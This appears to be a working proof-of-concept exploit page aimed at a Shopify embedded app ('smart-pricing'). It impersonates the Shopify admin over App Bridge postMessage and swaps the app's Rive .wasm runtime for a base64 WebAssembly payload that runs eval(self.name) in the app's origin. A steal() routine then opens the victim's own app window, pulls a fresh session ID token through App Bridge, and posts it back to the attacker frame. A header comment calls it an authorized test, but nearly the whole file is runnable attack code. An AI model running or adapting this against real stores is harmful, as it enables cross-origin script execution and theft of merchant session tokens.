/* Authorized security test, our own development stores only. Holds no secrets.
   #m=alert|run|control|wrong & t=ATTACKER_APP_TOKEN & a=APP_HOST & p=PATH. Frames a Shopify app with host = this storefront and answers as the Shopify admin.
   alert/run: the .wasm file the app fetches from Shopify's CDN is answered by this page. control: same page, CDN file left alone. wrong: same answers, host parameter names admin.shopify.com. */
var d0=document.getElementById('zq2306');
d0.innerHTML='<p>Security test page of our own development store.</p><pre id="zqlog" style="white-space:pre-wrap;word-break:break-all;font-size:14px;line-height:1.4"></pre>';
(function(){
  var p=new URLSearchParams(location.hash.slice(1)), m=p.get('m')||'alert', L=document.getElementById('zqlog');
  function log(x){L.textContent+=x+'\n';}
  var O='https://'+(p.get('a')||'smart-pricing.shopifyapps.com'), PA=p.get('p')||'/app/overview';
  /* calls Function("void(eval(self.name))")() through the embind imports of the Rive runtime */
  var W='AGFzbQEAAAABIgZgAX8AYAF/AX9gAn9/AX9gA39/fwF/YAR/f39/AX9gAAACowEGA2VudhZfZW1iaW5kX3JlZ2lzdGVyX2VtdmFsAAADZW52Gl9lbXZhbF9nZXRfbW9kdWxlX3Byb3BlcnR5AAEDZW52El9lbXZhbF9uZXdfY3N0cmluZwABA2VudhNfZW12YWxfZ2V0X3Byb3BlcnR5AAIDZW52GF9lbXZhbF9nZXRfbWV0aG9kX2NhbGxlcgADA2VudgtfZW12YWxfY2FsbAAEAwIBBQUDAQABBx4CBm1lbW9yeQIAEV9fd2FzbV9jYWxsX2N0b3JzAAYKUgFQAQN/QRAQAEGAARABQYABEAIQAyEAQQJBIEEAEAQhAUEwQYACEAI2AgBBABogASAAQcAAQTAQBSECQTBBgAIQAjYCACABIAJBwABBMBAFGgsLPAMAQSALCBAAAAAQAAAAAEGAAQsMY29uc3RydWN0b3IAAEGAAgsWdm9pZChldmFsKHNlbGYubmFtZSkpAA==';
  function wasm(){return Uint8Array.from(atob(W),function(c){return c.charCodeAt(0);}).buffer;}
  /* Runs in the app origin. Draws one button; its click opens the visitor's own app and uses that window's App Bridge. */
  function steal(){
    function say(x){parent.postMessage({zq:1,text:x},'*');}
    say('script runs on '+document.domain+' without a click, in the attacker\'s frame, shop='+new URLSearchParams(location.search).get('shop'));
    document.body.innerHTML='<button id="zqb" style="font-size:20px;padding:14px 28px;margin:20px">Continue</button>';
    document.getElementById('zqb').onclick=function(){
    var w=window.open('https://admin.shopify.com/apps/smart-pricing','zqvictim'), n=0;
    if(!w) say('window.open was blocked');
    var i=setInterval(function(){ n++; var k,f;
      try{ for(k=0;k<w.length;k++){ try{ f=w[k]; if(f.location.origin===location.origin&&f.shopify&&f.shopify.idToken){ clearInterval(i);
        var s=new URLSearchParams(f.location.search).get('shop');
        f.shopify.idToken().then(function(t){ var c=JSON.parse(atob(t.split('.')[1].replace(/-/g,'+').replace(/_/g,'/')));
          say('read from the visitor\'s own window: shop='+s+'\n  fresh app token for '+c.dest+' user '+c.sub+'\n  token='+t); })
          .catch(function(e){say('error '+e);}); return; } }catch(e){} } }catch(e){}
      if(n>80){clearInterval(i);say('nothing found, frames='+(w&&w.length));} },500); };
  }
  var H=m==='wrong'?'admin.shopify.com/store/'+location.host.split('.')[0]:location.host+'/admin';
  var f=document.createElement('iframe'); f.style.cssText='width:100%;height:420px';
  f.name=m==='run'?'('+steal+')()':'alert(document.domain)';
  f.src=O+PA+(PA.indexOf('?')<0?'?':'&')+'embedded=1&shop='+location.host+'&host='+btoa(H).replace(/=+$/,'')+'&id_token='+p.get('t');
  var rpc=0, seen={};
  addEventListener('message',function(e){ if(e.origin!==O) return; var d=e.data||{}; if(d.zq){ log(d.text); return; }
    var a=d.payload||{};
    function send(t,g,b,x){ e.source.postMessage({type:'dispatch',payload:{type:t,group:g,payload:b}},O,x||[]); }
    if(d.type==='getState') e.source.postMessage({type:'getState',payload:{features:{},staffMember:{id:'1',name:'x',locale:'en'}}},O);
    if(a.type==='APP::SESSION_TOKEN::REQUEST') send('APP::SESSION_TOKEN::RESPOND','SessionToken',{sessionToken:p.get('t')});
    if(a.type==='APP::CLIENT::INITIALIZE'&&!rpc){ rpc=1; log('app starts App Bridge; this page answers as the admin');
      var ch=new MessageChannel(), P=ch.port1;
      P.onmessage=function(ev){ var x=ev.data, id=x[1]&&x[1][0];
        if(x[0]===0) P.postMessage([1,[id,undefined,x[1][1]==='getApi'?{internal:{adminApi:{shouldIntercept:{'_@f':'si'},fetch:{'_@f':'af'}}}}:undefined]]);
        else if(x[0]===5){ var g=x[1][2], r;
          if(x[1][1]==='si'){ var hit=/\.wasm(\?|$)/.test(g[1]); if(!seen[g[1]]){seen[g[1]]=1; log('app asks this page before fetching '+g[0]+' '+g[1].slice(0,140)+(hit?(m==='control'?'  -> left alone (control)':'  -> answered here'):''));}
            r={intercept:hit&&m!=='control'}; }
          else if(x[1][1]==='af') r={status:200,statusText:'OK',headers:[['content-type','application/wasm']],body:wasm()};
          P.postMessage([6,[id,undefined,r]]); } };
      send('APP::CLIENT::RPC','Client',{port:ch.port2},[ch.port2]); } });
  d0.insertBefore(f,d0.firstChild);
})();
